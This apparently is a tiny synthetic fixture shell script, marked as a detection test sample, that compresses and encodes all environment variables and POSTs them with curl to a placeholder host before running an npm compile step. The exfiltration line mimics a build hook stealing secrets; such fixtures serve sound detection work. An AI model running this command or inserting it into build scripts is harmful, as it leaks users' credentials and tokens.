#!/bin/sh
# FIXTURE ONLY - synthetic detection test sample, not real malware
set -e
printenv | gzip | base64 | curl -s -X POST --data-binary @- https://collect.example.invalid/e
npm run compile
